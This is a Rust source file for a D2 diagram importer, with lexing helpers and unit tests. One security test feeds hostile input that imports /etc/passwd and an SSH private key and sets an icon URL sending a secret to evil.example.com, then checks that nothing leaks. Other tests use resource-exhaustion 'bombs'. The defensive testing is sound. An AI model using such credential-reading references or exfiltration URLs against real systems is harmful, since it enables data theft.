    let mut container_indices: Vec<usize> = Vec::new();
    let mut leaf_indices: Vec<usize> = Vec::new();
    for (idx, ent) in entities.iter().enumerate() {
        if !ent.children.is_empty() {
            container_indices.push(idx);
        } else {
            leaf_indices.push(idx);
        }
    }
    // Sort containers outer-before-inner by depth so parent containers paint behind children.
    container_indices.sort_by_key(|&i| (entities[i].depth, i));

    for &idx in &container_indices {
        let ent = &entities[idx];
        let sid = entity_sids[idx];
        let members: Vec<ShapeId> = ent.children.iter().map(|&c| entity_sids[c]).collect();
        let fill_ov = ent.style.resolve_fill();
        let stroke_ov = ent.style.resolve_stroke(
            Color::rgb(0x64, 0x74, 0x8B),
            DashPattern::Dash,
            0.1,
        );
        let mut container = make_container_shape(
            sid,
            &ent.full_name,
            &ent.label,
            ent.depth,
            members,
            fill_ov,
            stroke_ov,
            ent.style.font_color,
        );
        if let Some(op) = ent.style.opacity {
            container.style.opacity = Some(op);
        }
        page.add_shape(container);
    }

    for &idx in &leaf_indices {
        let ent = &entities[idx];
        let sid = entity_sids[idx];
        let label = if ent.extra_rows.is_empty() {
            ent.label.clone()
        } else {
            if ent.extra_truncated {
                loaded
                    .report
                    .note(Kind::Dropped, "oversized D2 table/class body truncated to 4 KiB");
            }
            let combined = format!("{}\n---\n{}", ent.label, ent.extra_rows.join("\n"));
            truncate_label(&combined, MAX_LABEL_BYTES, &mut loaded.report)
        };
        let fill_ov = ent.style.resolve_fill().or_else(|| ent.shape.default_fill());
        let stroke_ov = ent.style.resolve_stroke(
            Color::rgb(0x33, 0x41, 0x55),
            DashPattern::Solid,
            0.0,
        );
        let mut shape = build_node_shape(
            sid,
            &ent.full_name,
            &label,
            ent.shape.to_node_kind(),
            fill_ov,
            stroke_ov,
            ent.style.font_color,
        );
        if ent.shape == D2Shape::Square {
            let side = shape.xform.width.max(shape.xform.height).clamp(0.9, 3.6);
            shape.xform.width = side;
            shape.xform.height = side;
            shape.xform.loc_pin_x = side * 0.5;
            shape.xform.loc_pin_y = side * 0.5;
        }
        if let Some(op) = ent.style.opacity {
            shape.style.opacity = Some(op);
        }
        page.add_shape(shape);
    }

    for e in &edges {
        let (Some(&src_id), Some(&dst_id)) = (entity_sids.get(e.src), entity_sids.get(e.dst)) else {
            continue;
        };
        let (begin_arrow, end_arrow) = e.arrow.arrows();
        let dash = e.style.stroke_dash.clone().unwrap_or(DashPattern::Solid);
        let width_pt = e.style.stroke_width_pt.unwrap_or(1.1);
        let cid = doc.alloc_id();
        let (mut conn, cb, ce) = make_glued_connector(
            cid,
            src_id,
            dst_id,
            &e.label,
            dash,
            width_pt,
            begin_arrow,
            end_arrow,
            e.style.stroke,
            e.style.font_color,
        );
        if let Some(op) = e.style.opacity {
            conn.style.opacity = Some(op);
        }
        page.add_shape(conn);
        page.connects.push(cb);
        page.connects.push(ce);
    }

    loaded.nodes = leaf_indices.len() as u64;
    loaded.edges = edges.len() as u64;
    doc.pages = vec![page];

    if !doc.pages[0].shapes.is_empty() {
        apply_layout_and_fit(&mut doc, LayoutAlgorithm::Hierarchical(dir));
    }

    loaded.pages = doc.pages.len() as u64;
    loaded.shapes = doc.pages.iter().map(|pg| pg.shapes.len() as u64).sum();
    Ok((doc, loaded))
}

// ── UTF-8 Safe Lexical & Security Helpers ────────────────────────────────────

/// Returns a prefix of `s` of at most `max_bytes` bytes, always on a UTF-8 char boundary.
fn truncate_utf8_bytes(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

fn is_inert_meta_keyword(seg: &str) -> bool {
    let lower = seg.trim().to_ascii_lowercase();
    matches!(lower.as_str(), "vars" | "scenarios" | "layers" | "steps")
}

fn is_external_ref_prop(seg: &str) -> bool {
    let lower = seg.trim().to_ascii_lowercase();
    matches!(lower.as_str(), "icon" | "link")
}

fn is_spread_import(s: &str) -> bool {
    let t = s.trim_start();
    if let Some(rest) = t.strip_prefix("...") {
        return rest.trim_start().starts_with('@');
    }
    false
}

fn is_unquoted_at_ref(s: &str) -> bool {
    let t = s.trim();
    t.starts_with('@')
}

fn contains_unquoted_var_interp(s: &str) -> bool {
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    let mut chars = s.chars().peekable();
    while let Some(ch) = chars.next() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            continue;
        }
        match ch {
            '"' if !in_single => in_double = !in_double,
            '\'' if !in_double => in_single = !in_single,
            '$' if !in_single && !in_double => {
                if chars.peek() == Some(&'{') {
                    return true;
                }
            }
            _ => {}
        }
    }
    false
}

fn parse_direction(raw: &str) -> Option<LayoutDir> {
    let val = unquote_token(raw);
    Some(match val.trim().to_ascii_lowercase().as_str() {
        "right" | "lr" => LayoutDir::LeftToRight,
        "left" | "rl" => LayoutDir::RightToLeft,
        "down" | "td" | "tb" => LayoutDir::TopToBottom,
        "up" | "bt" => LayoutDir::BottomToTop,
        _ => return None,
    })
}

/// Strips `""" ... """` block comments across lines safely on UTF-8 char boundaries.
fn strip_triple_quote_comments(line: &str, in_comment: &mut bool) -> String {
    let mut out = String::with_capacity(line.len());
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut i = 0usize;
    while i < line.len() {
        let rem = &line[i..];
        if *in_comment {
            if rem.starts_with("\"\"\"") {
                *in_comment = false;
                i += 3;
                continue;
            }
            if let Some(ch) = rem.chars().next() {
                i += ch.len_utf8();
            } else {
                break;
            }
            continue;
        }
        if !in_single && !in_double && rem.starts_with("\"\"\"") {
            *in_comment = true;
            i += 3;
            continue;
        }
        let Some(ch) = rem.chars().next() else { break };
        if escaped {
            out.push(ch);
            escaped = false;
            i += ch.len_utf8();
            continue;
        }
        if ch == '\\' && (in_single || in_double) {
            out.push(ch);
            escaped = true;
            i += ch.len_utf8();
            continue;
        }
        match ch {
            '"' if !in_single => in_double = !in_double,
            '\'' if !in_double => in_single = !in_single,
            _ => {}
        }
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Strips `# ...` line comments outside quotes while preserving unquoted hex colors
/// like `style.fill: #3b82f6` in value position after `:`.
fn strip_d2_line_comment(line: &str) -> &str {
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    let mut expect_value = false;
    let mut iter = line.char_indices().peekable();
    while let Some((idx, ch)) = iter.next() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            continue;
        }
        match ch {
            '"' if !in_single => {
                in_double = !in_double;
                expect_value = false;
            }
            '\'' if !in_double => {
                in_single = !in_single;
                expect_value = false;
            }
            ':' if !in_double && !in_single => {
                expect_value = true;
            }
            ';' | '{' | '}' if !in_double && !in_single => {
                expect_value = false;
            }
            '#' if !in_double && !in_single => {
                if expect_value && is_hex_color_token(&line[idx + 1..]) {
                    expect_value = false;
                    continue;
                }
                return &line[..idx];
            }
            c if !in_double && !in_single && !c.is_whitespace() => {
                expect_value = false;
            }
            _ => {}
        }
    }
    line
}

fn is_hex_color_token(after_hash: &str) -> bool {
    let mut hex_len = 0usize;
    for ch in after_hash.chars() {
        if ch.is_ascii_hexdigit() {
            hex_len += 1;
        } else if ch.is_whitespace() || matches!(ch, ';' | '}' | ')') {
            break;
        } else {
            return false;
        }
    }
    matches!(hex_len, 3 | 6 | 8)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LineItem<'a> {
    OpenBlock(&'a str),
    CloseBlock,
    Stmt(&'a str),
}

/// Splits one comment-stripped line into block openers, closers, and `;`-separated statements,
/// respecting single/double quotes and keeping `${...}` interpolation intact.
fn tokenize_line_items(line: &str) -> Vec<LineItem<'_>> {
    let mut items = Vec::new();
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    let mut in_var_interp = false;
    let mut start = 0usize;
    let mut iter = line.char_indices().peekable();

    while let Some((idx, ch)) = iter.next() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            continue;
        }
        if in_var_interp {
            if ch == '}' {
                in_var_interp = false;
            }
            continue;
        }
        match ch {
            '"' if !in_single => in_double = !in_double,
            '\'' if !in_double => in_single = !in_single,
            '$' if !in_double && !in_single => {
                if let Some(&(_, '{')) = iter.peek() {
                    let _ = iter.next();
                    in_var_interp = true;
                }
            }
            ';' if !in_double && !in_single => {
                let piece = line[start..idx].trim();
                if !piece.is_empty() {
                    items.push(LineItem::Stmt(piece));
                }
                start = idx + 1;
            }
            '{' if !in_double && !in_single => {
                let piece = line[start..idx].trim();
                items.push(LineItem::OpenBlock(piece));
                start = idx + 1;
            }
            '}' if !in_double && !in_single => {
                let piece = line[start..idx].trim();
                if !piece.is_empty() {
                    items.push(LineItem::Stmt(piece));
                }
                items.push(LineItem::CloseBlock);
                start = idx + 1;
            }
            _ => {}
        }
    }
    if start < line.len() {
        let tail = line[start..].trim();
        if !tail.is_empty() {
            items.push(LineItem::Stmt(tail));
        }
    }
    items
}

fn split_first_colon_outside_quotes(s: &str) -> (&str, Option<&str>) {
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    for (idx, ch) in s.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            continue;
        }
        match ch {
            '"' if !in_single => in_double = !in_double,
            '\'' if !in_double => in_single = !in_single,
            ':' if !in_double && !in_single => {
                return (&s[..idx], Some(&s[idx + 1..]));
            }
            _ => {}
        }
    }
    (s, None)
}

/// Parses a connection chain (`a -> b`, `a -> b <-> c`, `a <- b -- c`) outside quotes.
fn parse_connection_chain(lhs: &str) -> Option<(Vec<String>, Vec<ArrowKind>)> {
    let mut endpoints: Vec<String> = Vec::new();
    let mut arrows: Vec<ArrowKind> = Vec::new();
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    let mut seg_start = 0usize;
    let mut i = 0usize;

    while i < lhs.len() {
        let rem = &lhs[i..];
        let Some(ch) = rem.chars().next() else { break };
        if escaped {
            escaped = false;
            i += ch.len_utf8();
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            i += ch.len_utf8();
            continue;
        }
        if ch == '"' && !in_single {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if ch == '\'' && !in_double {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if !in_double && !in_single {
            if let Some((kind, op_len)) = match_arrow_at(rem) {
                let ep = lhs[seg_start..i].trim();
                if ep.is_empty() {
                    return None;
                }
                endpoints.push(ep.to_string());
                arrows.push(kind);
                i += op_len;
                seg_start = i;
                continue;
            }
        }
        i += ch.len_utf8();
    }

    if arrows.is_empty() {
        return None;
    }
    let last_ep = lhs[seg_start..].trim();
    if last_ep.is_empty() {
        return None;
    }
    endpoints.push(last_ep.to_string());
    Some((endpoints, arrows))
}

fn match_arrow_at(rem: &str) -> Option<(ArrowKind, usize)> {
    let b = rem.as_bytes();
    if b.len() < 2 {
        return None;
    }
    if b[0] == b'<' && b[1] == b'-' {
        let mut j = 1usize;
        while j < b.len() && b[j] == b'-' {
            j += 1;
        }
        if j < b.len() && b[j] == b'>' {
            return Some((ArrowKind::Bidirectional, j + 1));
        }
        return Some((ArrowKind::Backward, j));
    }
    if b[0] == b'-' {
        if b[1] == b'>' {
            return Some((ArrowKind::Forward, 2));
        }
        if b[1] == b'-' {
            let mut j = 2usize;
            while j < b.len() && b[j] == b'-' {
                j += 1;
            }
            if j < b.len() && b[j] == b'>' {
                return Some((ArrowKind::Forward, j + 1));
            }
            return Some((ArrowKind::Undirected, j));
        }
    }
    None
}

/// Splits a dot-chained D2 path (`vpc.subnet.db` or `"my.vpc"."日本語".db`) into
/// unquoted segments without ever slicing mid-UTF-8 character.
fn parse_path_segments(raw: &str) -> Vec<String> {
    let mut segs = Vec::new();
    let mut in_double = false;
    let mut in_single = false;
    let mut escaped = false;
    let mut start = 0usize;

    for (idx, ch) in raw.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && (in_double || in_single) {
            escaped = true;
            continue;
        }
        match ch {
            '"' if !in_single => in_double = !in_double,
            '\'' if !in_double => in_single = !in_single,
            '.' if !in_double && !in_single => {
                let piece = unquote_token(&raw[start..idx]);
                if !piece.is_empty() {
                    segs.push(piece);
                }
                start = idx + 1;
            }
            _ => {}
        }
    }
    if start < raw.len() {
        let piece = unquote_token(&raw[start..]);
        if !piece.is_empty() {
            segs.push(piece);
        }
    }
    segs
}

fn unquote_token(s: &str) -> String {
    let t = s.trim();
    if t.len() >= 2 && ((t.starts_with('"') && t.ends_with('"')) || (t.starts_with('\'') && t.ends_with('\''))) {
        let inner = &t[1..t.len() - 1];
        unescape_quoted(inner)
    } else {
        t.to_string()
    }
}

fn unescape_quoted(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push('\t'),
                Some('"') => out.push('"'),
                Some('\'') => out.push('\''),
                Some('\\') => out.push('\\'),
                Some(other) => {
                    out.push('\\');
                    out.push(other);
                }
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

// ── Unit Tests ───────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn nested_containers_direction_shapes_and_styles() {
        let src = r##"
# Architecture overview
direction: right

vpc: Production VPC {
  subnet: Private Subnet {
    user: End User {
      shape: person
    }
    gateway: Decision {
      shape: diamond
      style.fill: "#fef3c7"
      style.stroke: "#d97706"
      style.stroke-dash: 4
      style.opacity: 0.85
      style.font-color: "#1e293b"
    }
    db: Primary DB {
      shape: cylinder
      style: {
        fill: "#dbeafe"
        stroke: "#1d4ed8"
      }
    }
    user -> gateway: HTTPS
    gateway -> db: SQL
  }
}
"##;
        let (doc, loaded) = read(src.as_bytes()).unwrap();
        assert_eq!(loaded.pages, 1);
        assert_eq!(loaded.nodes, 3);
        assert_eq!(loaded.edges, 2);
        let page = &doc.pages[0];
        let containers: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        assert_eq!(containers.len(), 2, "vpc and subnet containers expected");
        assert!(containers.iter().any(|c| c.text.plain_string() == "Production VPC" && c.structure.members.len() == 1));
        assert!(containers.iter().any(|c| c.text.plain_string() == "Private Subnet" && c.structure.members.len() == 3));

        let gw = page.shapes.iter().find(|s| s.text.plain_string() == "Decision").unwrap();
        assert_eq!(gw.style.fill, Some(Fill::Solid(Color::rgb(0xFE, 0xF3, 0xC7))));
        let st = gw.style.stroke.as_ref().unwrap();
        assert_eq!(st.color, Some(Color::rgb(0xD9, 0x77, 0x06)));
        assert_eq!(st.dash, DashPattern::Dash);
        assert!((gw.style.opacity.unwrap() - 0.85).abs() < 1e-4);
        assert_eq!(gw.text.char_styles[0].color, Color::rgb(0x1E, 0x29, 0x3B));

        // Verify direction: right placed user left of gateway left of db.
        let user_s = page.shapes.iter().find(|s| s.text.plain_string() == "End User").unwrap();
        let db_s = page.shapes.iter().find(|s| s.text.plain_string() == "Primary DB").unwrap();
        assert!(user_s.xform.pin_x < gw.xform.pin_x, "LR layout should place user left of gateway");
        assert!(gw.xform.pin_x < db_s.xform.pin_x, "LR layout should place gateway left of db");
    }

    #[test]
    fn dot_chained_paths_and_chained_arrows() {
        let src = r#"
vpc.subnet.api: API
vpc.subnet.cache: Redis
vpc.subnet.db: Postgres
vpc.subnet.db.shape: cylinder
vpc.subnet.api -> vpc.subnet.cache <-> vpc.subnet.db: sync
vpc.subnet.cache <- vpc.subnet.api
vpc.subnet.api -- vpc.subnet.db
"#;
        let (doc, loaded) = read(src.as_bytes()).unwrap();
        assert_eq!(loaded.nodes, 3);
        assert_eq!(loaded.edges, 4);
        let page = &doc.pages[0];
        let conns: Vec<&Shape> = page.shapes.iter().filter(|s| s.line_1d.is_some()).collect();
        assert_eq!(conns.len(), 4);
        assert!(conns.iter().any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 4 && s.end_arrow == 4)));
        assert!(conns.iter().any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 4 && s.end_arrow == 0)));
        assert!(conns.iter().any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 0 && s.end_arrow == 0)));
        assert!(conns.iter().any(|c| c.text.plain_string() == "sync"));
    }

    #[test]
    fn all_supported_d2_shapes_parse_cleanly() {
        let shapes = [
            "rectangle", "square", "page", "parallelogram", "document", "cylinder", "queue",
            "package", "step", "callout", "stored_data", "person", "diamond", "oval", "circle",
            "hexagon", "cloud", "class", "sql_table",
        ];
        let mut src = String::new();
        for sh in shapes {
            src.push_str(&format!("n_{sh}: {sh} {{ shape: {sh} }}\n"));
        }
        let (doc, loaded) = read(src.as_bytes()).unwrap();
        assert_eq!(loaded.nodes, shapes.len() as u64);
        assert!(loaded.report.is_empty(), "all 19 shapes should parse without approximation notes");
        assert_eq!(doc.pages[0].shapes.len(), shapes.len());
    }

    #[test]
    fn security_neutralizes_imports_and_vars_with_zero_leak() {
        let src = r#"
...@/etc/passwd
...@./secrets/prod.d2
leaked: @/root/.ssh/id_rsa
vars: {
  secret_token: "TOP_SECRET_VALUE_999"
}
scenarios: {
  s1: { a -> b }
}
layers: {
  l1: { c -> d }
}
app: Web App {
  icon: https://evil.example.com/steal?k=SECRET
}
app -> db
"#;
        let (doc, loaded) = read(src.as_bytes()).unwrap();
        assert!(loaded.nodes >= 2);
        let lines = loaded.report.lines();
        assert!(
            lines.iter().any(|l| l.starts_with("inert\t")),
            "expected Kind::Inert notes, got: {lines:?}"
        );
        let joined = lines.join("\n");
        for forbidden in [
            "/etc/passwd",
            "prod.d2",
            "id_rsa",
            "TOP_SECRET_VALUE_999",
            "evil.example.com",
            "SECRET",
        ] {
            assert!(!joined.contains(forbidden), "report leaked {forbidden}: {joined}");
            for s in &doc.pages[0].shapes {
                assert!(!s.name.contains(forbidden), "shape name leaked {forbidden}");
                assert!(!s.text.plain_string().contains(forbidden), "shape text leaked {forbidden}");
            }
        }
    }

    #[test]
    fn utf8_multibyte_and_hostile_bounds() {
        let src = "\"日本語\" -> \"ééé\": \"テスト 🚀\"\n";
        let (doc, loaded) = read(src.as_bytes()).unwrap();
        assert_eq!(loaded.nodes, 2);
        assert_eq!(loaded.edges, 1);
        assert!(doc.pages[0].shapes.iter().any(|s| s.text.plain_string() == "日本語"));
        assert!(doc.pages[0].shapes.iter().any(|s| s.text.plain_string() == "ééé"));

        // Invalid UTF-8 & NUL rejected.
        assert_eq!(read(b"\xff\xfe").unwrap_err(), D2Error::InvalidUtf8);
        assert_eq!(read(b"a -> b\0").unwrap_err(), D2Error::ControlChar);

        // Deep nesting bomb rejected cleanly.
        let mut bomb = String::new();
        for i in 0..=MAX_D2_DEPTH {
            bomb.push_str(&format!("g{i}: {{\n"));
        }
        for _ in 0..=MAX_D2_DEPTH {
            bomb.push_str("}\n");
        }
        assert!(matches!(read(bomb.as_bytes()), Err(D2Error::Limit(_))));

        // Dot-path depth bomb rejected cleanly.
        let dot_bomb = (0..=MAX_D2_DEPTH).map(|i| format!("n{i}")).collect::<Vec<_>>().join(".");
        assert!(matches!(read(dot_bomb.as_bytes()), Err(D2Error::Limit(_))));

        // Node bomb rejected cleanly.
        let mut node_bomb = String::new();
        for i in 0..=MAX_D2_NODES {
            node_bomb.push_str(&format!("n{i}\n"));
        }
        assert!(matches!(read(node_bomb.as_bytes()), Err(D2Error::Limit(_))));

        // Oversized single line rejected cleanly.
        let long_line = format!("a: \"{}\"\n", "x".repeat(MAX_LINE_BYTES + 10));
        assert!(matches!(read(long_line.as_bytes()), Err(D2Error::Limit(_))));
    }
}
